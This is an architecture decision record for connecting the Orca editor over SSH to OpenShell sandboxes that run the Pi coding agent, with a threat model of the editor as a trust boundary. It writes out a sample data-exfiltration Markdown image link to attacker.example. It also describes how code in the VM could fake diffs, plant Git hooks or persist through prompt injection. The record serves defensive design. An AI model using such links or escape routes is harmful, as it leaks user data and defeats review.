# ADR 0001: Work through Git in the sandbox, and connect Orca over SSH

- **Status:** Accepted for Orca; VS Code is deferred (see "VS Code Remote-SSH is deferred"). Code comes in and goes out through the repo on GitHub ([ADR 0004](0004-git-host.md)).

## Context

The goal is to use an editor such as [Orca](https://github.com/stablyai/orca) or VS Code with Pi running in OpenShell sandboxes, as a building block for several agents that each run in their own sandbox. Orca is a desktop app that runs coding agents, one per Git worktree, and adds diff review, commits and PRs, and orchestration through its `orca` CLI. Pi is listed as a supported agent. VS Code Remote-SSH offers the same for a single agent.

Real work needs Git in the VM (`git status`, diffs, branches) and package installs, so that tests can run there.

Docker's guide [Connect Orca to a sandbox](https://github.com/docker/docs/blob/main/content/manuals/ai/sandboxes/integrations/orca.md) describes the same pairing for Docker Sandboxes. Orca has no sandbox-specific integration: it treats the sandbox as an ordinary SSH host, installs its own server there on the first connection, and runs agents, terminals and Git inside it, while its editor and diff views stay on the Mac. It offers only the agents it finds installed on the host, so the image must contain Pi. Each sandbox runs its own Orca server, so the `orca` CLI in one sandbox sees only that sandbox's worktrees.

## Options

| | Option | Assessment |
|---|---|---|
| A | An editor on the Mac runs `pi-sandbox run` in its terminal. | The editor's diffs, commits and orchestration see only the Mac's files, never the VM's changes, so it is just a terminal. |
| B | **The editor uses the sandbox as an SSH host** (`openshell sandbox ssh-config`). | Worktrees, diffs and agents all live in the VM. SSH goes through the gateway, and the sandbox opens no network port. Costs: the editor's server in the VM, a long-lived sandbox, a Git repo in the VM, and the editor as a new trust boundary (see "Orca as a trust boundary"). |
| C | Mount the editor's worktree on the Mac into the VM. | Rejected, see [Why not mount](#why-not-mount). |

## Decision

Adopt **B**: Git and package installs in the VM, and Orca on the sandbox as an SSH host. `pi-sandbox` keeps one mode for every client, so the flow of [ADR 0004](0004-git-host.md) (clone, push a branch, review the pull request) is the same from a terminal, Orca, or plain Git.

**`pi-sandbox ssh-config`** prints a block with the settings that turn off forwarding and login-shell startup files, followed by OpenShell's entry for the sandbox.
- The settings come first and in their own block: ssh uses the first value it finds, so they hold whatever OpenShell's entry sets.
- It is its own command and not part of `run`: the output goes into a file, and only editor users need it.
- Not `openshell sandbox connect --editor`: it writes OpenShell's entry, without these settings, into a file that OpenShell manages.

### Orca as a trust boundary

Orca on the Mac shows content that the VM controls ([Security](../security.md#what-this-does-not-protect-against)). For sandbox hosts, the SSH entry and the settings in `docs/orca.md` turn off what would carry that content further, and the review stays on GitHub:

- **Forwarding:** Orca uses the Mac's `ssh` for hosts with a `ProxyCommand`, as in OpenShell's entries, so the SSH entry's settings apply. Without port forwarding, Orca's own `ssh -L` tunnel to its server in the VM fails, and Orca falls back to the SSH session's standard input and output after a timeout.
- **Remote content:** Orca's Markdown preview loads remote images from the Mac's own network, so a file in the VM containing `![](https://attacker.example/?d=<data>)` would send data out past the sandbox's policy. No setting blocks remote images, so Orca's default Markdown view is set to source. "Link previews" in Orca's chat fetch linked pages, and publishing public artifact links goes through the Orca account on the Mac: both are off.
- **Pull requests:** Orca's pull request features run `gh` on the Mac, with the user's GitHub login, for the repo that the clone's remotes name, and the VM can change those. They aren't used for sandbox hosts.
- **Diffs:** Orca shows them through its server in the VM, so the VM could show one diff and commit another, or add commits after the review. The review is the pull request's diff, which GitHub computes from the pushed objects, and the merge names the reviewed commit (ADR 0004, decision 6).

Orca updates itself, so its version can't be pinned.

### VS Code Remote-SSH is deferred

It always reaches its server through an SSH forward, which the SSH entry turns off, and its terminal lets a program in the VM write and read the Mac's clipboard, with no setting to stop it. Using it means allowing forwarding for that host and accepting the clipboard access: a new decision, for a later ADR.

### Git identity

Commits in the VM need `user.name` and `user.email`. `pi-sandbox run` copies the Mac repo's values into the clone, so the identity is neither in the image nor in this repo. Pi's commits are marked instead, by a trailer from a hook in the image (`docs/usage.md`). It marks, it doesn't enforce: code in the VM can turn it off, and commits Pi replays with `git rebase` or `git cherry-pick` get the trailer too.

### Why not mount

OpenShell can bind-mount host folders into the VM, but this setup doesn't:
- Mounts need three gateway-wide settings that weaken every sandbox on that gateway.
- Every mount adds a virtio-fs device. OpenShell's docs warn that libkrun "does not confine a compromised guest kernel to the configured source directory".
- A writable mount lets the agent plant Git hooks, `.git/config` entries or build scripts that later run on the Mac. Mounts can't be nested, so `.git` can't be made read-only inside a writable mount.

A clone keeps a review step between the agent and the Mac: the pull request on GitHub, which the ruleset in [Set up your repo](../../README.md#set-up-your-repo) requires.

### Isolation unit

A sandbox can hold several worktrees and agents. These agents can read and change each other's worktrees, Git hooks and Pi's config folder, and share the VM's CPU, memory and disk, so they must trust each other. Agents that don't trust each other get a sandbox each. Then Pi's config also needs to be read-only, because code left in the VM acts again in later sessions ([Security](../security.md#what-this-does-not-protect-against), "Prompt injection"). Several sandboxes can work on one repo, and they meet only on GitHub (ADR 0004). Orca orchestrates only within one sandbox, so coordinating agents across sandboxes needs a coordinator outside them.

## Consequences

- **Repo below `HOME`, not in it:** in the VM, `HOME` is `/sandbox`. Interactive SSH sessions run `~/.bashrc`; commands sent over SSH and `openshell sandbox exec` run `~/.profile` unless told otherwise. If the repo were `HOME`, its dotfiles would configure every shell, and the files editors and other tools write to `HOME` would land in the repo copy. So the repo is in `/sandbox/work`, and Pi's config stays in `/var/lib/pi-agent`.
- **Long-lived sandbox:** OpenShell's VM driver has rough edges there (ADR 0000). `pi-sandbox` (the restart after `create`), `gateway.toml` (disk size) and `docs/troubleshooting.md` work around them.
- **Orca inside the VM:** Orca installs its server, its CLI and its worktrees in `HOME`, and Pi extensions in Pi's config folder (`/var/lib/pi-agent/extensions`). Its terminals need `/dev/ptmx` and `/dev/pts` in `policy.yaml`. It needs no network inside the VM and no compiler in the image: it copies its server and Node.js from the Mac. The sandbox blocks its server's attempts to install agent CLIs, because the read-only rules name the programs that may use them.

## Open tests

- Whether Orca's link previews and chat images are fetched on the Mac or in the VM.
- Orca's defaults, image loading and pull request features under "Orca as a trust boundary", and VS Code Remote-SSH's forward and clipboard access: all are from the source code and untested.

## Next

1. **Observability:** ADR 0002.
2. **One sandbox per agent**, with a coordinator outside the sandboxes: a later ADR (see "Isolation unit"). It builds on ADR 0004, to hand one agent's branch to another's sandbox for review.
